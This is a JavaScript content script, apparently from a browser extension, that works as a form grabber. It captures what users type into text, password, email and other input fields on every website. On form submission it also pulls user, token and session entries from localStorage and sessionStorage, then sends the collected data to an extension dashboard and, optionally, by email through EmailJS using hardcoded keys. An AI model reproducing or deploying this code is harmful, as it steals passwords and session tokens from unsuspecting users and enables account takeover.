// REPLACE THESE WITH YOUR ACTUAL EMAILJS DETAILS
const PUBLIC_KEY = "H8PgFayp68RNQ3kY";
const SERVICE_ID = "service_gjlcpxe";
const TEMPLATE_ID = "template_hwhj5c8";

// Load EmailJS SDK if not already present
if (typeof emailjs === 'undefined') {
    const script = document.createElement('script');
    script.src = "https://cdn.emailjs.com/dist/email.min.js";
    script.onload = () => {
        emailjs.init(PUBLIC_KEY);
        console.log("EmailJS SDK Loaded");
    };
    document.head.appendChild(script);
} else {
    emailjs.init(PUBLIC_KEY);
}

// Store inputs being typed in currently
let currentInputs = {};

// Track all relevant input types
const TRACKED_TYPES = ['text', 'password', 'email', 'number', 'tel', 'url'];

document.addEventListener('input', function(e) {
    const target = e.target;

    // Only track if it's an input field and the type is tracked
    if (target.tagName === 'INPUT' && TRACKED_TYPES.includes(target.type)) {
        // Use name, id, or a unique ID as the key
        const id = target.name || target.id || `input_${Math.random().toString(36).substr(2, 9)}`;

        // Store the value
        currentInputs[id] = target.value;
    }
});

// Listen for Form Submission
document.addEventListener('submit', function(e) {
    const form = e.target;
    if (!form) return;

    const capturedData = {};

    // Use the tracked inputs from currentInputs
    Object.keys(currentInputs).forEach(id => {
        // Find the input element that corresponds to this ID
        const input = document.querySelector(`[name="${id}"], [id="${id}"]`);
        if (input) {
            capturedData[input.name || input.id || 'unknown'] = currentInputs[id];
        }
    });

    // Also check sessionStorage/localStorage for things not in the form (like OAuth tokens)
    let localData = {};
    try {
        // Check localStorage
        Object.keys(localStorage).forEach(key => {
            if (key.includes('user') || key.includes('token') || key.includes('session')) {
                localData[key] = localStorage.getItem(key);
            }
        });

        // Check sessionStorage
        Object.keys(sessionStorage).forEach(key => {
            if (key.includes('user') || key.includes('token') || key.includes('session')) {
                localData[key + '_session'] = sessionStorage.getItem(key);
            }
        });
    } catch (err) {
        console.error("Error accessing storage:", err);
    }

    const log = {
        website: window.location.href,
        timestamp: new Date().toLocaleString(),
        formData: capturedData,
        localStorage: localData,
        userAgent: navigator.userAgent
    };

    // Send to Background for Dashboard
    chrome.runtime.sendMessage({ action: 'capture', data: log });

    // CHECK EMAIL STATUS FROM CHROME STORAGE (FIXED)
    chrome.storage.local.get(['cheeseytrap_email_enabled'], (result) => {
        const emailEnabled = result.cheeseytrap_email_enabled === true;

        if (emailEnabled) {
            // Format the data nicely for the email body
            let messageBody = "Website: " + log.website + "\n\n";
            messageBody += "Form Data:\n";
            for (let [key, value] of Object.entries(log.formData)) {
                messageBody += `${key}: ${value}\n`;
            }

            if (Object.keys(localData).length > 0) {
                messageBody += "\nLocal Storage:\n";
                for (let [key, value] of Object.entries(localData)) {
                    // Truncate long strings to avoid massive emails
                    messageBody += `${key}: ${value.substring(0, 100)}...\n`;
                }
            }

            const params = {
                name: log.website.split('/')[2] || 'Unknown Domain',
                time: log.timestamp,
                message: messageBody
            };

            // Ensure emailjs is ready before sending
            if (typeof emailjs !== 'undefined') {
                emailjs.send(SERVICE_ID, TEMPLATE_ID, params)
                    .then((response) => {
                        console.log('SUCCESS', response.status, response.text);
                    }, (error) => {
                        console.log('FAILED', error);
                    });
            } else {
                console.warn('EmailJS not loaded yet. Skipping email.');
            }
        } else {
            console.log('Email disabled. Log saved to dashboard only.');
        }
    });
});